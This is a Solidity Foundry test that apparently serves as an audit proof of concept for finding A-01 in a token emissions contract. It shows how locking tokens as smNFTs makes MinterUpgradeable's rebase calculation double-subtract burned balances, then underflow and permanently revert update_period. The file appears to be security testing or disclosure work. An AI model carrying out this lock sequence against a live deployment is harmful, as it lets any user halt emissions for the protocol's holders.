// SPDX-License-Identifier: MIT
pragma solidity 0.8.13;

import "forge-std/Test.sol";
import {Black} from "contracts/Black.sol";
import {VotingEscrow} from "contracts/VotingEscrow.sol";
import {MinterUpgradeable} from "contracts/MinterUpgradeable.sol";

contract MockRD { function checkpoint_token() external {} }
contract MockGM {
    address public base;
    constructor(address b) { base = b; }
    function notifyRewardAmount(uint256 amount) external {
        // mimic GaugeManager: pull the approved emission
        (bool ok,) = base.call(abi.encodeWithSignature("transferFrom(address,address,uint256)", msg.sender, address(this), amount));
        require(ok);
    }
    function getBlackGovernor() external pure returns (address) { return address(0); }
}

/// A-01: MinterUpgradeable.calculate_rebase subtracts smNFT balances that VotingEscrow has already burned.
contract A01_RebaseSmNFT is Test {
    Black black;
    VotingEscrow ve;
    MinterUpgradeable minter;
    address alice = address(0xA11CE); // ordinary liquid holder
    address bob = address(0xB0B);     // any user (or attacker) creating smNFT locks

    function setUp() public {
        vm.warp(10_000_000);
        black = new Black();
        black.mint(alice, 100e18);
        black.mint(bob, 150e18);
        ve = new VotingEscrow(address(black), address(0), address(0));
        MockGM gm = new MockGM(address(black));
        minter = new MinterUpgradeable();
        minter.initialize(address(gm), address(ve), address(new MockRD()));
        black.setMinter(address(minter));
        address[] memory c = new address[](0);
        uint[] memory a = new uint[](0);
        minter._initialize(c, a, 0);
    }

    function _smnft(address who, uint256 amt) internal {
        vm.startPrank(who);
        black.approve(address(ve), amt);
        ve.create_lock(amt, 0, true); // isSMNFT = true; duration ignored for smNFT? unlock checked first
        vm.stopPrank();
    }

    function test_A01_rebaseDoubleSubtractsBurnedSmNFT() public {
        // Before any smNFT: circulating = 250e18 of 250e18 supply.
        uint256 r0 = minter.calculate_rebase(1000e18);
        // the formula: weekly * (circ/supply)^2 / 2 = 500e18 when all supply circulates
        assertEq(r0, 500e18);

        // bob locks 50e18 as smNFT (burned by VotingEscrow)
        vm.startPrank(bob);
        black.approve(address(ve), 50e18);
        ve.create_lock(50e18, 7 days, true);
        vm.stopPrank();
        assertEq(black.totalSupply(), 200e18, "smNFT value burned from totalSupply");
        assertEq(ve.smNFTBalance(), 50e18);

        // Real liquid supply = 200e18 (alice 100 + bob 100), locked = 50 (+5 bonus).
        // Intended: circ = 200, supply = 250 + 5  -> rebase = 1000 * (200/255)^2 / 2 ~= 307.57e18
        uint256 rebase = minter.calculate_rebase(1000e18);
        uint256 w = 1000e18; uint256 c = 200e18; uint256 s = 255e18;
        uint256 intended = ((w * c) / s) * c / (2 * s);
        // Code: circ = 200 + 5 - (0 + 50 + 5) = 150, supply = 205 -> much lower
        assertLt(rebase, intended, "rebase understated");
        emit log_named_uint("rebase (code)", rebase);
        emit log_named_uint("rebase (intended)", intended);

        // bob converts the rest of his liquid BLACK: smNFT total (150) now exceeds liquid supply (100)
        vm.startPrank(bob);
        black.approve(address(ve), 100e18);
        ve.create_lock(100e18, 7 days, true);
        vm.stopPrank();

        vm.expectRevert(stdError.arithmeticError);
        minter.calculate_rebase(1000e18);

        // update_period (called by every GaugeManager.distribute*) is now bricked
        vm.warp(block.timestamp + 2 * 1800);
        assertTrue(minter.check());
        vm.expectRevert(stdError.arithmeticError);
        minter.update_period();
    }
}
